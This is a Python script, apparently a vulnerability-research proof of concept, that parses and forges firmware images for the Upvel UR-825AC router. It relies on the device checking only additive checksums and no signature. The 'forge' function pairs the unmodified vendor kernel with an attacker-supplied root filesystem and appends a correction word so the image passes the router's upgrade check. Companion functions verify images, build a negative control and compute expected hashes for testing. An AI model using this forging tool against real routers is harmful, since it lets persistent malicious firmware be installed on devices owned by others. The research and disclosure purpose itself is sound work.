#!/usr/bin/env python3
"""Parser / forger for the Realtek-style multi-section firmware container used by Upvel UR-825AC
(verified against /bin/image_upgrade, verify loop 0x401d8c-0x401fb4 in the 12.07.16 rootfs).

Container = chain of sections. Each section: 16-byte header + `len` bytes of data.
  header+0x0  4-byte magic   'cs6c'/'cr6c' = kernel (type 1), 'w6cg' = web pages (type 2), 'r6cr' = rootfs (type 3)
  header+0x4  (not checked)
  header+0x8  burn offset    -> lseek() on /dev/mtdblock0|4 (kernel/web); rootfs is written at offset 0
  header+0xc  len (BE u32)   must be < 0x800001
Integrity = additive checksum only: kernel/rootfs: sum of BE u16 halfwords over ceil(len/2) == 0 (mod 2^16);
web: sum of bytes == 0 (mod 256). No signature, no key, no cryptographic hash anywhere.
usage:
  python3 -I rtkfw.py check  <image>                 # parse + verify (what image_upgrade checks)
  python3 -I rtkfw.py forge  <vendor_image> <new_rootfs.bin> <out_image>
  python3 -I rtkfw.py control <poc_evil.bin> <poc_bad.bin>        # negative control (1 byte flipped, checksum not fixed)
  python3 -I rtkfw.py expect  <vendor_image> <poc_evil.bin> <outdir>  # zeroed stand-ins + expected md5 values
"""
import sys,struct,hashlib
KIND={b'cs6c':1,b'cr6c':1,b'w6cg':2,b'r6cr':3}
def csum(kind,d):
    if kind in (1,3):
        d=d+b'\0'*(len(d)&1)
        return sum(struct.unpack('>%dH'%(len(d)//2),d))&0xffff
    return sum(d)&0xff
def fix(kind,d):
    """append the correction word so that the additive checksum becomes zero"""
    if kind in (1,3):
        pad=b'\0' if len(d)&1 else b''
        s=csum(kind,d)
        return d+pad+struct.pack('>H',(-s)&0xffff)
    return d+bytes([(-csum(kind,d))&0xff])
def sections(b):
    off=0;out=[]
    while off+16<=len(b):
        sig=b[off:off+4]
        if sig not in KIND: break
        f4,addr,ln=struct.unpack_from('>III',b,off+4)
        out.append((off,sig,f4,addr,ln))
        off+=16+ln
    return out,off
def check(path):
    b=open(path,'rb').read()
    secs,end=sections(b);ok=True
    print('file %s size %d'%(path,len(b)))
    for off,sig,f4,addr,ln in secs:
        kind=KIND[sig];d=b[off+16:off+16+ln]
        s=csum(kind,d);res=(s==0 and ln<0x800001)
        ok&=res
        print('  section @%#08x magic=%s type=%d field+4=%#010x burn_off(+8)=%#010x len=%d checksum=%#06x -> %s'%(
            off,sig.decode(),kind,f4,addr,ln,s,'OK' if res else 'FAIL'))
    print('  end of sections @%#x, trailing bytes %d'%(end,len(b)-end))
    print('  image_upgrade verdict: %s'%('ACCEPT (all magic+checksum tests passed)' if ok and secs else 'REJECT'))
    return ok
def forge(vendor,new_rootfs,out):
    b=open(vendor,'rb').read()
    secs,end=sections(b)
    k=secs[0];assert k[1] in (b'cs6c',b'cr6c')
    img=bytearray(b[k[0]:k[0]+16+k[4]])            # vendor kernel/boot section, byte-identical
    r=secs[1];assert r[1]==b'r6cr'
    d=fix(3,open(new_rootfs,'rb').read())           # attacker rootfs + additive correction word
    img+=b'r6cr'+struct.pack('>III',r[2],r[3],len(d))+d
    open(out,'wb').write(img)
    print('forged image %s: kernel section %d bytes (vendor, unmodified) + rootfs section %d bytes (attacker)'%(out,16+k[4],len(d)))
def control(src,dst,off=1500000):
    """negative control: identical image, one payload byte inverted, additive checksum NOT recomputed"""
    b=bytearray(open(src,'rb').read()); b[off]^=0xff; open(dst,'wb').write(b)
    print('control %s: byte %d (%#x) inverted, md5 %s'%(dst,off,off,hashlib.md5(bytes(b)).hexdigest()))
def expect(vendor,evil,outdir):
    """exact-size zeroed stand-ins for the rootfs partitions + the md5 values the flashed partitions must show"""
    import hashlib,json
    from pathlib import Path
    m=lambda d: hashlib.md5(d).hexdigest()
    v=open(vendor,'rb').read(); e=open(evil,'rb').read()
    vs,_=sections(v); es,_=sections(e); k=v[:16+vs[0][4]]; er=e[16+es[0][4]+16:]; vr=v[16+vs[0][4]+16:]
    Path(outdir,'mtd1.blank').write_bytes(b'\0'*len(er)); Path(outdir,'mtd5.blank').write_bytes(b'\0'*len(vr))
    vals={'kernel_section_md5':m(k),'kernel_section_len':len(k),'evil_rootfs_section_md5':m(er),'evil_rootfs_len':len(er),
          'vendor_rootfs_section_md5':m(vr),'vendor_rootfs_len':len(vr),'mtd1_blank_md5':m(b'\0'*len(er)),'mtd5_blank_md5':m(b'\0'*len(vr))}
    print(json.dumps(vals,indent=1))
if __name__=='__main__':
    if sys.argv[1]=='check': sys.exit(0 if check(sys.argv[2]) else 1)
    if sys.argv[1]=='forge': forge(*sys.argv[2:5])
    if sys.argv[1]=='control': control(*sys.argv[2:4])
    if sys.argv[1]=='expect': expect(*sys.argv[2:5])
